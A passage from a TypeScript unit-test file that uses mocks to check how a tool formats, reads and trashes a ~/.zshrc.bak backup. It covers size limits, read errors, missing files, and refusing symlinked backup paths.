        canonicalPath: `${homedir()}/.zshrc.bak`,
        stat: { size: 1048576 * 2.5, mtime: new Date() } as any,
      });
      expect((await getBackupInfo()).sizeFormatted).toBe("2.5 MB");
    });
  });

  describe("readBackupFile", () => {
    it("should return backup content when file exists", async () => {
      const backupContent = "# Backup content\nexport PATH=/usr/bin";
      mockInspectBackupPath.mockResolvedValue({
        ok: true,
        exists: true,
        canonicalPath: `${homedir()}/.zshrc.bak`,
        stat: { size: backupContent.length, mtime: new Date() } as any,
      });
      mockAccess.mockResolvedValue(undefined);
      mockReadFile.mockResolvedValue(backupContent);

      const result = await readBackupFile();

      expect(result).toBe(backupContent);
      expect(mockReadFile).toHaveBeenCalledWith(`${homedir()}/.zshrc.bak`, { encoding: "utf8" });
    });

    it("should return null when backup file does not exist", async () => {
      expect(await readBackupFile()).toBeNull();
    });

    it("should return null when backup exceeds size limit", async () => {
      mockInspectBackupPath.mockResolvedValue({
        ok: true,
        exists: true,
        canonicalPath: `${homedir()}/.zshrc.bak`,
        stat: { size: 5 * 1024 * 1024, mtime: new Date() } as any,
      });
      mockValidateFileSize.mockReturnValue(false);

      expect(await readBackupFile()).toBeNull();
      expect(mockReadFile).not.toHaveBeenCalled();
    });

    it("should return null when read fails", async () => {
      mockInspectBackupPath.mockResolvedValue({
        ok: true,
        exists: true,
        canonicalPath: `${homedir()}/.zshrc.bak`,
        stat: { size: 10, mtime: new Date() } as any,
      });
      mockAccess.mockResolvedValue(undefined);
      mockReadFile.mockRejectedValue(new Error("Read error"));

      expect(await readBackupFile()).toBeNull();
    });
  });

  describe("deleteBackup", () => {
    it("should trash regular backup file successfully", async () => {
      const backupPath = `${homedir()}/.zshrc.bak`;
      mockInspectBackupPath.mockResolvedValue({
        ok: true,
        exists: true,
        canonicalPath: backupPath,
        stat: { size: 10, mtime: new Date() } as any,
      });
      mockAccess.mockResolvedValue(undefined);

      await expect(deleteBackup()).resolves.toBeUndefined();
      expect(mockTrash).toHaveBeenCalledWith(backupPath);
    });

    it("should throw error when backup file does not exist", async () => {
      await expect(deleteBackup()).rejects.toThrow("No backup file found to delete");
      expect(mockTrash).not.toHaveBeenCalled();
    });

    it("should refuse symlinked or directory backups before calling trash", async () => {
      mockInspectBackupPath.mockResolvedValue({
        ok: false,
        reason: "symlink_backup",
        message: "Refusing to use symlinked backup path",
      });

      await expect(deleteBackup()).rejects.toThrow(/symlinked backup/i);
      expect(mockTrash).not.toHaveBeenCalled();
    });
  });
});
